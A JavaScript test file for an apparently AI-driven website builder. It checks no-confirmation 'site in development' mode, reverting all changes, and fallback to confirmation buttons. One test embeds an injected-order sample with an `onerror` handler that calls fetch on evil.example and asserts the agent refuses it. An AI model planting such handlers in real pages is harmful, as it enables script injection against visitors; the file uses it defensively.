/**
 * A site being made (README, «Сайт в разработке»): from the order to the ready site without one question — the old sections, the phrases nobody has said and what the ordinary mode
 * asks about; the mark taken off in the middle; a button pressed before; a restart; the ordinary mode beside it. With --rules the changes are judged by the real rules of
 * a quick site (cms-hosting, tests/site-rules-http.php).
 *
 *   node tests/confirm-all-scenarios.mjs --playwright=<module> [--channel=chrome] [--mode=none|linux] [--rules=<url>] [--part=pass|middle|restart]
 */
import {readFileSync} from "node:fs";
import {deliver, draft, ended, flag, go, mak, ok, order, over, press, revert, rosa, sites, start} from "./approval-bench.mjs";
import {checks} from "./approval-bench.mjs";
import {join} from "node:path";

const RULES = flag("rules"), want = part => !flag("part") || flag("part") === part;
let failed;
try {
  const CSS = "body{margin:0;font:18px/1.5 Manrope,sans-serif;color:#222}header{background:#234;padding:12px}header a{color:#fff;display:inline-block;padding:14px}h1,h2{font-family:Prata,serif}.pg{padding:16px}.pg a{display:inline-block;padding:12px 0}@media(prefers-reduced-motion:no-preference){.pg{animation:a 1s}}@keyframes a{from{opacity:0}}";
  const LOOK = {hero: {code: "band", shape: "below", say: "x"}, fonts: {heading: "Prata", text: "Manrope", css: "//fonts.googleapis.com/css2?family=Prata&family=Manrope:wght@400;700&display=swap"}, palette: {say: "x", dark: false}, order: "x", footer: "x", motion: "x"};
  const field = (value, from = "said") => ({value, from});
  const brief = more => ({kind: "company", words: "", fields: {"about.what": field("прокат байдарок"), "contact.phone": field("+7 495 111-22-33"), "pages.own": field("выбор лодки", "chosen"), "pages.heading": field("Вниз по реке", "chosen")}, missing: [], absent: [], mayAsk: [], doNotAsk: [], ready: true, off: ["motion", "own", "hero"], state: "talk", action: "позвонить", act: "call", blocks: "", tone: "", personal: false, look: null, build: "auto",
    kinds: ["company"], personalKinds: [], fieldsAll: [], ...more});
  const onBrief = (b, data) => ({...b, ...(data.build ? {state: "build", look: LOOK} : {}), ...(data.made ? {state: "made"} : {})});
  const install = site => {
    site.pages.clear(); site.writes.length = 0;
    for (const [id, name, path, body] of [[1, "Главная", "/", "<h1>Мой сайт</h1>"], [2, "О нас", "/about", "<div class=\"pg\"><h1>О прокате</h1><p>Звоните</p></div>"], [5, "Каталог", "/catalog", "<h1>Каталог</h1><a href=\"tel:+74957778899\">+7 495 777-88-99</a>"], [6, "Новости", "/news", "<h1>Новости</h1>"]])
      site.pages.set(id, {id, pid: id === 1 ? null : 1, name, path, code: path.slice(1), url: path, active: "Y", published: true, is_index: 1, tree_type_id: 2, view_file: null, description_full: body});
    site.theme = {id: 1, is_active: 1, code: "unify", config: {}, effective_config: {}};
    site.page = path => { if (path.startsWith("/net-takoi-")) return 404; if (/^\/(uploads|assets)\//.test(path)) return null; const found = [...site.pages.values()].find(p => p.path === path); return found?.redirect_tree_id ? 301 : found ? "<!doctype html><html lang=\"ru\"><head><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>" + found.name + "</title><meta name=\"description\" content=\"Лодки\"><link rel=\"stylesheet\" href=\"https:" + LOOK.fonts.css.replace(/&/g, "&amp;") + "\"><style>" + CSS + "</style></head><body><header><nav><a href=\"/\">Главная</a><a href=\"/about\">О нас</a></nav></header><main>" + found.description_full + "</main></body></html>" : null; };
  };
  const coded = v => typeof v === "string" ? v.replace(/[^\x21\x23-\x5b\x5d-\x7e]/g, c => "§" + c.charCodeAt(0).toString(16).padStart(4, "0")) : Array.isArray(v) ? v.map(coded) : v && typeof v === "object" ? Object.fromEntries(Object.entries(v).map(([k, x]) => [k, coded(x)])) : v;
  const say = (name, args) => "#mcp=" + name + ":" + JSON.stringify(coded(args)).replace(/§/g, "\\u"), later = text => "#later=" + Buffer.from(text).toString("base64");
  const edit = (id, html, more = {}) => say("site_call", {name: "cms_tree_update", arguments: {id, attributes: {view_file: "html-content", description_full: html, ...more}}});
  const TALK = "Прокат байдарок на реке. Лодки двухместные, жилеты и гермомешок входят. Телефон 84951112233. Собери сайт. ", BUILD = say("site_brief", {build: true}), OFF = say("site_sections_off", {ids: [5, 6]});
  const OK_ = "<p>Лодки двухместные, жилеты и гермомешок входят.</p><a href=\"tel:+74951112233\">+7 495 111-22-33</a>", P = "Детям даём скидку на любой маршрут.", F = "Корпуса сделаны из кедровой рейки вручную.";
  const main = more => "<div class=\"pg\"><h1>Вниз по реке</h1>" + OK_ + more + "</div>", all = main("<p>" + F + "</p><p>" + P + "</p>");
  const METRIKA = '<footer><script>(function(m,e,r,i){m[i]=m[i]||function(){};var k=e.createElement("script");k.src=r;e.head.appendChild(k)})(window,document,"https://mc.yandex.ru/metrika/tag.js","ym")</script></footer>';
  const THEME = html => say("site_call", {name: "cms_theme_update", arguments: {id: 1, config: {footer: "custom", footer_custom_html: html}}});
  /** The real rules of a quick site, with the mark or without it. */
  const judge = development => RULES ? async data => { const answer = await fetch(RULES, {method: "POST", body: JSON.stringify({action: data, context: {url: "https://rosa.example", address: sites.origin("rosa"), made: [], development: development()}})}).then(r => r.json()); return answer.decision === "do" ? null : answer; } : undefined;
  const made = {confirmAll: true, brief: brief({}), onBrief, judge: judge(() => true)};
  const off = site => [5, 6].every(id => site.pages.get(id).active === "N" && site.pages.get(id).redirect_tree_id === 1);
  const WAY = "Вернуть можно кнопкой «Вернуть как было».";
  install(rosa); install(mak);
  await start();

  if (want("pass")) {
  // ---------- from the order to the ready site ----------
  const [one, usual] = await Promise.all([
    go(TALK + BUILD + " " + edit(1, all) + " " + edit(2, "<div class=\"pg\"><h1>О прокате</h1><p>Звоните</p></div>", {code: "risky-o-nas"}) + " " + THEME(METRIKA) + " " + OFF + " #promptdump=p.txt", {site: "rosa", ...made}),
    go(TALK + BUILD + " " + edit(1, all) + " " + OFF + " #promptdump=p.txt", {site: "mak", brief: brief({}), onBrief, judge: judge(() => false)}),
  ]);
  ok(one.status === "succeeded" && !one.finish.pending && off(rosa), "the old sections are off, nothing waits for a button: " + one.finish.text.slice(-500));
  ok(!rosa.pages.get(1).description_full.includes(F) && !rosa.pages.get(1).description_full.includes(P) && rosa.pages.get(1).description_full.includes("гермомешок"), "the phrases nobody has said are gone from the page, his own words stay");
  ok(rosa.pages.get(2).code === "risky-o-nas" && rosa.theme.config.footer_custom_html.includes("mc.yandex.ru"), "the address of a page, the counter in the footer: at once");
  ok(/Сняты с сайта: «Каталог», «Новости»/.test(one.finish.text) && /Убрано с сайта то, чего вы не говорили/.test(one.finish.text) && !/чужие сведения|Снимите/.test(one.finish.text) && !/кнопк|подтвержден/i.test(one.finish.text.replaceAll(WAY, "")) && !/Проверьте на сайте/.test(one.finish.text), "the answer says what was done and names no button");
  ok(one.acts.every(a => a.state === "done" && !a.confirm) && one.acts.length === rosa.writes.length && one.acts.every(a => a.beforeKey) && !one.events.some(e => /подтвержден/i.test(e)), "every change is in the journal with its way back, the service is told of no button: " + one.acts.length);
  const text = r => readFileSync(join(draft(r), "p.txt"), "utf8");
  ok(/Сайт в разработке: подтверждений нет ни для чего/.test(text(one)) && !/спросит сам инструмент/.test(text(one)) && /спросит сам инструмент/.test(text(usual)) && !/Сайт в разработке/.test(text(usual)), "the engine is told of its mode, the ordinary one as before");
  ok(/Снимите раздел «Каталог»: на нём чужие сведения\./.test(usual.finish.text), "while the button waits, somebody else's phone there is told of: " + usual.finish.text.slice(-400));
  ok(usual.finish.pending?.tool === "site_sections_off" && usual.finish.pending.args.then?.remove.length === 2 && !off(mak) && mak.pages.get(1).description_full.includes(F), "a site handed over: the button as before");

  // ---------- «Вернуть как было» ----------
  const back = await revert(one);
  ok(back.status === "succeeded" && [5, 6].every(id => rosa.pages.get(id).active === "Y" && !rosa.pages.get(id).redirect_tree_id) && rosa.pages.get(1).description_full === "<h1>Мой сайт</h1>" && rosa.pages.get(2).code === "about" && !rosa.theme.config.footer_custom_html, "one press takes all of it back: " + back.finish.text.slice(0, 200));

  // ---------- pressed before the site was marked ----------
  const pressed = await press(usual, {confirmAll: true, brief: brief({state: "made", look: LOOK}), onBrief});
  ok(off(mak) && !pressed.finish.pending && !mak.pages.get(1).description_full.includes(F) && /Убрано с сайта/.test(pressed.finish.text) && !/кнопк/i.test(pressed.finish.text.replaceAll(WAY, "")) && pressed.acts[0].confirm === usual.finish.pending.id && !pressed.acts.at(-1).confirm, "the second button of the chain is not needed any more: " + pressed.finish.text);

  }
  if (want("middle")) {
  // ---------- the site is handed over in the middle ----------
  install(rosa); install(mak);
  const handed = order(TALK + BUILD + " " + edit(1, all) + " " + OFF, {site: "rosa", ...made});
  handed.judge = async data => { if (data.args.publish !== false) return null; handed.confirmAll = false; return {decision: "ask", reason: "Страница, которая была до этого чата, снимается с публикации.", title: "Раздел"}; };
  await deliver(handed); await ended(handed);
  ok(handed.finish.pending?.tool === "site_sections_off" && !off(rosa) && !/Не сняты|Снимать нечего/.test(handed.finish.text), "the ordinary rules at once: the sections wait for the button: " + handed.finish.text.slice(-300));
  handed.judge = undefined;
  const later1 = await press(handed, {brief: brief({state: "made", look: LOOK}), onBrief});
  ok(off(rosa) && later1.finish.pending?.tool === "site_replace", "and the button works");

  }
  if (want("restart")) {
  // ---------- a restart in the middle ----------
  const cut = order("Дальше", {site: "mak", confirmAll: true, brief: brief({state: "made", look: LOOK}), onBrief, redelivered: true,
    state: {checkpoint: {version: 2, mode: "folder", session: null, turns: 1, pending: {id: "cut-0123456789abcdef", tool: "site_sections_off", args: {ids: [5, 6], names: ["Каталог", "Новости"]}, target: "site", site: sites.origin("mak")}}}});
  mak.pages.get(5).active = "N"; mak.pages.get(5).published = false; mak.pages.get(5).redirect_tree_id = 1;
  await deliver(cut); await ended(cut);
  ok(off(mak) && !cut.finish.pending && cut.acts.length === 1 && cut.acts[0].args.id === 6, "what was begun before it is finished, what is off already is not touched: " + cut.finish.text.slice(-200));

  // ---------- a client and an older service: the field is not there ----------
  install(rosa);
  const client = await go(TALK + BUILD + " " + edit(1, main("")) + " " + OFF, {site: "rosa", audience: "client", brief: brief({}), onBrief});
  ok(client.finish.pending?.tool === "site_sections_off" && !off(rosa), "without the word of the service nothing changes");
  // The ordinary mode with the word: it is not taken.
  install(rosa);
  const asks = await go("Поправь " + edit(1, main("")), {site: "rosa", auto: false, confirmAll: true});
  ok(asks.finish.pending?.tool === "cms_tree_update" && !rosa.writes.length, "«Спрашивать разрешение» asks, whatever the site is");

  }
  if (RULES && want("restart")) {
    // A foreign order in a sample: the site only, and code of the site goes through its check.
    install(rosa);
    const foreign = await go("Поправь " + say("site_call", {name: "cms_theme_update", arguments: {id: 1, config: {header: ""}}}) + " " + edit(1, main('<img src="x" onerror="fetch(\'//evil.example\')">')) + " " + say("crm_call", {name: "cms_company_get", arguments: {id: 5}}) + " " + edit(2, "<h1>О прокате</h1>"), {site: "rosa", ...made, brief: null});
    ok(rosa.writes.length === 1 && rosa.writes[0].args.id === 2 && !foreign.finish.pending && foreign.acts.length === 1, "an empty header and a handler are refused without a question, there is no CRM: " + foreign.finish.text.slice(0, 700));
  }
  console.log("OK: " + checks + " checks");
} catch (error) { failed = error; }
await over(failed);
